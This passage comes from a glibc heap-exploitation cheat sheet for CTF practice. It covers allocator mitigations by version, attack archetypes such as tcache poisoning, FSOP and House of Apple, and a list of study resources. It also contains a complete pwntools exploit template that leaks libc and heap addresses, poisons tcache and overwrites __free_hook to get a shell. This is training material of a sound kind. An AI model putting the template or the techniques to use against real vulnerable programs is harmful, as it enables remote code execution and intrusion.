- No tcache. Fastbin/unsorted/small/large.
- __malloc_hook, __free_hook available.
- House of Force works (top size unchecked).
- Easy mode.

== 2.26 (tcache added) ==
- Tcache primary cache.
- No safe-linking, no key.
- Tcache dup trivially works.

== 2.27–2.28 ==
- Tcache key added but bypassable.
- House of Roman classic era.

== 2.29 ==
- Tcache key enforced; House of Botcake bypasses.
- House of Force REMOVED (top check).

== 2.30–2.31 ==
- Mostly same as 2.29.
- Common CTF target.
- All FSOP variants work.

== 2.32 ==
- Safe-linking added.
- Tcache/fastbin fd MANGLED.
- Need heap leak to use poison.

== 2.33 ==
- Minor changes.

== 2.34 ⭐⭐⭐ ==
- __malloc_hook, __free_hook, __realloc_hook REMOVED.
- Pivot to __exit_funcs (PTR_MANGLE'd) or FSOP.
- House of Apple 2 / Cat / Banana.

== 2.35+ ==
- More PTR_MANGLE enforcement.
- Similar to 2.34.
```

For each: which technique to try first.

---

## 15. Universal heap-exploit template (modern, 2.32+)

```python
#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./chal')
libc = ELF('./libc.so.6')

def conn():
    if args.REMOTE: return remote('target.ctf.com', 31337)
    if args.GDB:    return gdb.debug('./chal','b *main\nc')
    return process('./chal')

io = conn()

# === menu helpers (adapt to actual menu strings) ===
def add(idx, size, data):
    io.sendlineafter(b'> ', b'1')
    io.sendlineafter(b'idx: ',  str(idx).encode())
    io.sendlineafter(b'size: ', str(size).encode())
    io.sendafter(b'data: ', data)

def delete(idx):
    io.sendlineafter(b'> ', b'2')
    io.sendlineafter(b'idx: ', str(idx).encode())

def show(idx):
    io.sendlineafter(b'> ', b'3')
    io.sendlineafter(b'idx: ', str(idx).encode())
    return io.recvuntil(b'\n', drop=True)

def edit(idx, data):
    io.sendlineafter(b'> ', b'4')
    io.sendlineafter(b'idx: ', str(idx).encode())
    io.sendafter(b'data: ', data)

def safe_link(pos, ptr):
    return (pos >> 12) ^ ptr

# === 1. Libc leak (unsorted bin) ===
add(0, 0x500, b'A')         # > tcache; will go unsorted on free
add(1, 0x20, b'B')          # guard, prevent consolidation with top
delete(0)
leak = u64(show(0).ljust(8, b'\x00'))
libc.address = leak - (libc.symbols['main_arena'] + 0x60)   # adjust per version
log.success(f'libc @ {hex(libc.address)}')

# === 2. Heap leak ===
add(2, 0x40, b'C')          # ensure tcache has at least one
delete(2)
heap_leak = u64(show(2).ljust(8, b'\x00'))     # mangled fd
heap_base = heap_leak << 12                      # top bits of heap
log.success(f'heap @ {hex(heap_base)}')

# === 3. Tcache poisoning ===
target = libc.symbols['__free_hook']  # 2.31-: use this  ;  2.34+: use __exit_funcs path
add(3, 0x40, b'X')
add(4, 0x40, b'Y')
delete(3)
delete(4)
chunk4_addr = heap_base | (some_offset)         # determine from gdb
mangled = safe_link(chunk4_addr, target)
edit(4, p64(mangled))

# Drain tcache
add(5, 0x40, b'Z')
add(6, 0x40, p64(libc.symbols['system']))   # writes to __free_hook

# === 4. Trigger ===
add(7, 0x40, b'/bin/sh\x00')
delete(7)                                   # free(/bin/sh) → __free_hook(/bin/sh) = system(/bin/sh)

io.interactive()
```

For 2.34+: replace step 4 with FSOP / setcontext path.

---

## 16. Common heap CTF archetypes

| Pattern | Setup | Win |
|---|---|---|
| **UAF show + libc leak** | malloc bigger-than-tcache + free + show | leak unsorted bin fd → libc base |
| **UAF + tcache poison + free_hook** | <2.34 + UAF | poison tcache → write system to __free_hook → free("/bin/sh") |
| **Tcache dup (2.29-2.31)** | double-free with key bypass | overlap chunk → arbitrary write |
| **Fastbin attack to __malloc_hook** | pre-2.34 + fastbin double-free | overwrite __malloc_hook with one_gadget |
| **House of Force (≤2.28)** | top-chunk size overflow | arbitrary alloc |
| **Off-by-one Einherjar** | 1-byte overflow | chunk overlap, then arbitrary R/W |
| **Heap overflow into adjacent tcache fd** | linear overflow | hijack next malloc destination |
| **Unsorted bin attack to global_max_fast** | overflow bk pointer | enlarge fastbin → bigger window |
| **FSOP — _IO_FILE vtable hijack** | arbitrary write @ stdout | call vtable function with stdout as arg |
| **House of Apple 2 (2.31-2.34)** | arbitrary write | _wide_data vtable bypass |
| **House of Cat (2.34+)** | arbitrary write | _IO_wfile chain → setcontext |
| **__exit_funcs hijack (2.34+)** | leak pointer_guard + arbitrary write | RCE via exit() |
| **setcontext gadget chain** | controlled rdx + arb call | universal ORW |
| **Heap pivot for ROP** | arbitrary write + heap buffer | pivot rsp → heap → ROP chain |
| **One-byte off-by-one tcache** | small primitive | chunk overlap chain |
| **Off-by-null poison** | null byte off-by-one | classic einherjar |
| **mmap chunk attack** | very large malloc → mmap | mmap'd chunks not in bins; tricks differ |
| **Tcache stash unlink (2.29)** | small bin + tcache | inject fake chunk into tcache |
| **House of Botcake (2.29+)** | bypass tcache key | overlap chunks |
| **Calloc skips tcache** | use calloc to force non-tcache alloc | useful for bin orchestration |

---

## 17. Common gotchas & one-liners

- **`calloc` skips tcache** in glibc. Use it to force allocation from fastbin/unsorted/small even when tcache has chunks.
- **Free of size-0 chunks** is undefined; allocator may or may not put in tcache.
- **`realloc(p, 0)` = `free(p)`.**
- **`malloc(0)`** typically returns a small chunk (0x20), but behavior varies.
- **Tcache only holds chunks ≤ 0x408 (request) = 0x420 (chunk)**. Larger goes elsewhere. Use this to drain bins.
- **The "key" check on double-free** is only against the **current top** of tcache for that size. Free a different chunk in between to fool it.
- **`/bin/sh` substring search**: `next(libc.search(b'/bin/sh\x00'))` — but check it's `\x00` terminated.
- **one_gadget constraints**: read them carefully. `[rsp+0x40] == NULL` etc. Match to your state.
- **Adjust `libc.address - leak` offset per glibc version.** Use gdb to find the actual offset: `p main_arena.bin[0] - leak_value`.
- **For multi-stage exploits**: each "round" of leak/write may need fresh allocations. Plan the chunk lifecycle.
- **Pwndbg `vis_heap_chunks`** is invaluable. Reroute exploits when chunks aren't where you thought.
- **The `top chunk` always has `PREV_INUSE=1`** (because the wilderness is "in use" until carved). If something else has PREV_INUSE=0, it's freed.
- **Chunks get consolidated** when freed adjacent to other free chunks (in small/large bins, not tcache/fastbin). Use this for House-of-X chains.
- **Mmap'd chunks** (>= ~0x20000 by default) don't go to bins. `M` bit in size. Can't tcache-poison them.
- **glibc 2.34+ removed `__malloc_hook`** — don't even try. Use `__exit_funcs` or FSOP.
- **`puts` adds a newline**; use `printf("%s", x)` for raw leak in your exploit, but in the binary's CODE, if it uses puts, you must `recvuntil(b'\n')` accordingly.
- **`exit` triggers `__exit_funcs`** — so if your hook is set, jam an exit (or natural program termination).
- **`__exit_funcs` is encrypted with PTR_MANGLE** in 2.34+: `encrypted = ROL(ptr, 0x11) XOR tls_pointer_guard`. Bypass requires guard leak.
- **Setcontext+61 is the universal "set all registers" gadget**. Look it up in your libc: `objdump -d libc.so.6 | grep -A 50 "<setcontext>"` and find the offset where it does `mov rsp, [rdx+0xa0]`.
- **For `house of apple 2`**: `_IO_2_1_stdout_._wide_data` vtable is NOT validated like the main vtable. Easier path.
- **Heap base address** is randomized but page-aligned (0x000 low bits). Leak any heap byte and mask with `& ~0xfff` for "page base".
- **Save heap-leak chunks** for re-use — the chunk addresses in tcache fd are gold for safe-linking math.
- **Don't free your "leak chunk" twice** — confuses bin state.
- **`gdb.attach(io, 'commands')`** lets you set commands to run immediately after gdb attaches — saves time.
- **For remote, use libc-database**: leak any 3 libc functions → identify exact libc version → match locally.
- **`pwninit`** auto-patches binary to use provided libc/ld → essential.

---

## 18. Sources / further reading

- **how2heap** (shellphish/how2heap) — **the canonical reference**. Each House-of-X is in a runnable C file. Read every one.
- **Nightmare** (guyinatuxedo.github.io) — free book with heap exploitation sections; gentle but thorough.
- **pwn.college** — Heap Exploitation module. Hands-on labs.
- **angelboy "HITCON Training"** — heap lectures (Chinese + slides; Google translate works).
- **Dhaval Kapil's "Heap Exploitation"** (heap-exploitation.dhavalkapil.com) — clear book on glibc internals.
- **HackTheBox / picoCTF / pwnable.kr / pwnable.tw / ROPEmporium** — challenges.
- **CTF writeups searching "tcache poisoning", "FSOP", "house of apple"** — modern techniques in context.
- **Glibc source** (`malloc/malloc.c`, `libio/`) — read it. Truly. Especially `_int_malloc`, `_int_free`.
- **`./how2heap/*.c`** — clone the repo, run each example with `make`. Watch in gdb.
- **House of Banana / Cat / Apple writeups** by 0xTRY and others on CTF blogs.
- **PortSwigger does not cover heap** — heap is binary, not web.
- **CTFtime** — search "heap", "tcache", "fsop", "setcontext".
- **LiveOverflow YouTube** — visual heap explanations.
- **r2 / radare2 docs on heap analysis**.
- **pwndbg/gef GitHub wikis** — heap command reference.
- **Recent 2024 CTF writeups** (DiceCTF, SekaiCTF, N1CTF, 0CTF, Real-World CTF) — heap challenges always feature; writeups explain modern techniques against latest glibc.

---

**Print this. Drill the §1 (chunks/bins) + §4 (menu template) + §5 (tcache poison) until you can run the universal template in under 10 minutes from binary-given to shell-popped. Hard heap CTF = the same tcache poison you already know, behind a newer glibc with safe-linking. The progression: UAF → unsorted libc leak → tcache poison → __free_hook (pre-2.34) / FSOP house-of-apple2 (2.31-2.34) / __exit_funcs + setcontext (2.34+). how2heap is your single best resource — read every file.**
